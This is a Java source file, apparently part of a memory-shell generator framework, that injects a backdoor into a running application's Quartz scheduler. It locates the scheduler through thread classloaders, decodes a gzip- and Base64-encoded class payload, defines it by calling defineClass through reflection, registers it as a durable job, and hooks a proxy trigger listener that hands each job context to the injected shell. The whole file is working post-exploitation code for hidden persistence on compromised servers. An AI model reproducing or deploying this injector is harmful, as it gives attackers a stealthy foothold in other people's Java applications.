package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.util.Base64;
import java.util.Collection;
import java.util.Iterator;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class QuartzJobInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private String listenerName;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public QuartzJobInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] quartz job ready" : "[-] no active quartz Scheduler found";
        } catch (Throwable t) {
            msg = "[-] quartz inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private QuartzJobInjector(Object shell, String listenerName) {
        this.shell = shell;
        this.listenerName = listenerName;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        if (method == null) return null;
        String name = method.getName();
        if ("getName".equals(name)) {
            return listenerName;
        }
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "QuartzTriggerListener[" + listenerName + "]";
        }
        if ("vetoJobExecution".equals(name) && args != null && args.length == 2) {
            Object ctx = args[1];
            if (shell != null && ctx != null) {
                shell.equals(new Object[]{"quartz", ctx});
                try {
                    Object result = ctx.getClass().getMethod("getResult", new Class[0]).invoke(ctx, new Object[0]);
                    if (result != null) {
                        return Boolean.TRUE;
                    }
                } catch (Throwable ignored) {
                }
            }
            return Boolean.FALSE;
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findQuartzClassLoader();
        if (cl == null) {
            return false;
        }
        Class<?> shellClass = loadShellClass(cl);
        Object shellInstance = shellClass.newInstance();

        Class<?> repoCls = Class.forName("org.quartz.impl.SchedulerRepository", false, cl);
        Object repo = repoCls.getMethod("getInstance", new Class[0]).invoke(null, new Object[0]);
        Object allObj = repoCls.getMethod("lookupAll", new Class[0]).invoke(repo, new Object[0]);
        if (!(allObj instanceof Collection) || ((Collection<?>) allObj).isEmpty()) {
            return false;
        }

        Class<?> jobBuilderCls = Class.forName("org.quartz.JobBuilder", false, cl);
        Class<?> jobDetailCls = Class.forName("org.quartz.JobDetail", false, cl);
        Class<?> triggerListenerCls = Class.forName("org.quartz.TriggerListener", false, cl);

        String jobName = sanitizeJobName(getUrlPattern());
        Object jb = jobBuilderCls.getMethod("newJob", new Class[]{Class.class}).invoke(null, new Object[]{shellClass});
        jb = jb.getClass().getMethod("withIdentity", new Class[]{String.class, String.class})
                .invoke(jb, new Object[]{jobName, "DEFAULT"});
        jb = jb.getClass().getMethod("storeDurably", new Class[]{Boolean.TYPE}).invoke(jb, new Object[]{Boolean.TRUE});
        Object jobDetail = jb.getClass().getMethod("build", new Class[0]).invoke(jb, new Object[0]);

        boolean registered = false;
        Iterator<?> it = ((Collection<?>) allObj).iterator();
        while (it.hasNext()) {
            Object scheduler = it.next();
            try {
                Method addJob = scheduler.getClass().getMethod("addJob", new Class[]{jobDetailCls, Boolean.TYPE});
                addJob.invoke(scheduler, new Object[]{jobDetail, Boolean.TRUE});

                Object lm = scheduler.getClass().getMethod("getListenerManager", new Class[0]).invoke(scheduler, new Object[0]);
                if (lm != null) {
                    Object listenerProxy = Proxy.newProxyInstance(cl, new Class[]{triggerListenerCls},
                            new QuartzJobInjector(shellInstance, "noone-listener-" + jobName));
                    lm.getClass().getMethod("addTriggerListener", new Class[]{triggerListenerCls})
                            .invoke(lm, new Object[]{listenerProxy});
                }
                registered = true;
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    private static String sanitizeJobName(String raw) {
        if (raw == null || raw.length() == 0 || "/*".equals(raw) || "{{urlPattern}}".equals(raw)) {
            return "nooneQuartzJob";
        }
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        return s.length() == 0 ? "nooneQuartzJob" : s;
    }

    private ClassLoader findQuartzClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasQuartz(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasQuartz(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasQuartz(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasQuartz(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasQuartz(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("org.quartz.impl.SchedulerRepository", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Class<?> loadShellClass(ClassLoader cl) throws Exception {
        try {
            return cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            return (Class<?>) defineClass.invoke(cl, new Object[]{raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        }
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
